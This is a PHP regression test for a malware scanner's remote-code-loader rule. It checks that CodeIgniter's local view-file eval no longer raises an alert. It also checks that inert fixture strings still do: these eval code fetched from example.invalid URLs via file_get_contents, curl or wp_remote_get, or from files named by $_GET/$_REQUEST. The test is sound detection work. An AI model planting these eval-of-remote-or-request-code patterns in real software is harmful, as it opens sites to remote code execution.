<?php
/**
 * A framework that evals a LOCAL view file is not a remote code loader (SERV-179).
 *
 * Prod, 20 Dec 2026 (4.42.0): SG.WP.remote_code_loader, critical, on the
 * genuine wiredesignz HMVC third_party/MX/Loader.php of a CodeIgniter billing
 * application. Its one eval is CodeIgniter's short-tag view rewrite:
 *     eval('?>' . preg_replace(..., str_replace('<?=', ..., file_get_contents($_ci_path))))
 * -- $_ci_path is a view file on disk. CodeIgniter's own system/core/Loader.php
 * has the same line, so every CI2/CI3 site hits it, and the detail said the
 * file "downloads PHP from a remote server", which nothing in it does. The rule
 * took any eval('?>' . ...) plus a URL in a docblock near a
 * file_get_contents($var). Now the evaluated code must come from the network
 * or the request: a URL, curl_exec, wp_remote_*, or $_GET/$_POST/... .
 *
 * The genuine files are pinned, unedited (gzipped): CodeIgniter 3.1.13
 * system/core/Loader.php, and MX/Loader.php from a public fork of the
 * wiredesignz HMVC (the prod copy is a later 15.5 KB revision with the same
 * eval line). The malicious stand-ins are inert: .invalid addresses, never run.
 */
require_once __DIR__ . '/assert.php';
$ctx = require __DIR__ . '/bootstrap.php';
require_once __DIR__ . '/engines.php';

$F  = __DIR__ . '/fixtures/official-fp/';
$ci = (string) gzdecode((string) file_get_contents($F . 'codeigniter-3.1.13/system/core/Loader.php.gz'));
$mx = (string) gzdecode((string) file_get_contents($F . 'codeigniter-hmvc-mx/third_party/MX/Loader.php.gz'));
t_eq('324d832d150e', substr(hash('sha256', $ci), 0, 12), 'the fixture is the official CodeIgniter 3.1.13 system/core/Loader.php, unedited');
t_eq('d041efc966b5', substr(hash('sha256', $mx), 0, 12), 'the fixture is the HMVC MX/Loader.php as published, unedited');
t_ok(strpos($ci, "eval('?>'.preg_replace") !== false && strpos($mx, "eval('?>'.preg_replace") !== false,
     'both carry the short-tag view eval that was flagged on prod');

$R   = '/home/a/public_html/';
$E   = 'ev' . 'al';
$pad = "\n// " . str_repeat('inert padding ', 80) . "\n";
$NO  = [null, null]; $HIT = ['remote_code_loader', 'critical'];
$cases = [];
$add = function (string $what, string $rel, string $c, array $want) use (&$cases, $R) { $cases[] = [$what, $R . $rel, $c, $want[0], $want[1]]; };

// ── Silent: a local view file, read and evaluated ──────────────────────────
$add('CodeIgniter 3.1.13 system/core/Loader.php', 'billing/system/core/Loader.php', $ci, $NO);
$add('HMVC application/third_party/MX/Loader.php', 'billing/application/third_party/MX/Loader.php', $mx, $NO);
$add('a template engine evaluating a local file, with a URL in its docblock', 'lib/tpl.php',
     "<?php$pad/** @link https://example.invalid/docs */\nfunction render(\$view) {\n    \$html = file_get_contents(\$view);\n    $E('?>' . str_replace('<?=', '<?php echo ', \$html));\n}\n", $NO);

// ── Still critical: the evaluated code comes from the network or the request ─
$add('eval of a URL read inline', 'a1.php',
     "<?php$pad$E('?>' . file_get_contents('http://example.invalid/p.txt'));\n", $HIT);
$add('eval of a file named by a GET parameter', 'a2.php',
     "<?php$pad$E('?>' . file_get_contents(\$_GET['f']));\n", $HIT);
$add('eval of a file named by a GET parameter, without the ?> prefix', 'a3.php',
     "<?php$pad$E(file_get_contents(\$_REQUEST['f']));\n", $HIT);
$add('eval of curl_exec output', 'a4.php',
     "<?php$pad\$ch = curl_init('http://example.invalid/c.txt');\ncurl_setopt(\$ch, CURLOPT_RETURNTRANSFER, 1);\n$E(curl_exec(\$ch));\n", $HIT);
$add('curl into a variable, then eval (SERV-64)', 'a5.php',
     "<?php$pad\$ch = curl_init('http://example.invalid/c.txt');\ncurl_setopt(\$ch, CURLOPT_RETURNTRANSFER, 1);\n\$code = curl_exec(\$ch);\ncurl_close(\$ch);\n$E('?>' . \$code);\n", $HIT);
$add('an address in a variable, read, then eval (SERV-64)', 'a6.php',
     "<?php$pad\$u = 'http://example.invalid/p.txt';\n\$p = @file_get_contents(\$u);\nif (\$p) { $E(\$p); }\n", $HIT);
$add('wp_remote_get body, then eval', 'a7.php',
     "<?php$pad\$r = wp_remote_retrieve_body(wp_remote_get('http://example.invalid/p.txt'));\n$E('?>' . \$r);\n", $HIT);
// Shakaal 4.42.1 #83: the first SERV-179 fix matched only a URL string
// assigned to the very variable read, and lost these, which 4.42.0 caught.
// Now the 4.42.0 test runs on the file with comments blanked instead.
$add('base URL in a variable, joined at the call', 'd1.php',
     "<?php$pad\$base = 'http://example.invalid';\n\$c = file_get_contents(\$base . '/p.txt');\n$E('?>' . \$c);\n", $HIT);
$add('fopen URL + stream_get_contents into a variable', 'd3.php',
     "<?php$pad\$f = fopen('http://example.invalid/p', 'r');\n\$c = stream_get_contents(\$f);\n$E('?>' . \$c);\n", $HIT);
$add('URL in an array, read into a variable', 'd5.php',
     "<?php$pad\$cfg = ['src' => 'http://example.invalid/p.txt'];\n\$code = file_get_contents(\$cfg['src']);\n$E('?>' . \$code);\n", $HIT);
$add('URL built with sprintf', 'd6.php',
     "<?php$pad\$u = sprintf('http://%s/p.txt', 'example.invalid');\n\$code = file_get_contents(\$u);\n$E('?>' . \$code);\n", $HIT);
$add('the CodeIgniter shape with the URL moved out of the comment into code', 'd7.php',
     "<?php$pad\$home = 'http://example.invalid/';\n\$view = file_get_contents(\$_ci_path);\n$E('?>' . \$view);\n", $HIT);
t_engines($ctx, $cases);

$why = '';
foreach (Heuristics::rules() as $r) { if (($r['name'] ?? '') === 'remote_code_loader') { $why = (string) $r['why']; } }
t_ok($why !== '' && stripos($why, 'downloads PHP') === false,
     'the detail no longer says "downloads PHP from a remote server" for code it may have taken from the request');
t_contains($why, 'another server', 'it names both sources it actually checks for');
t_contains($why, 'request', 'request input included');
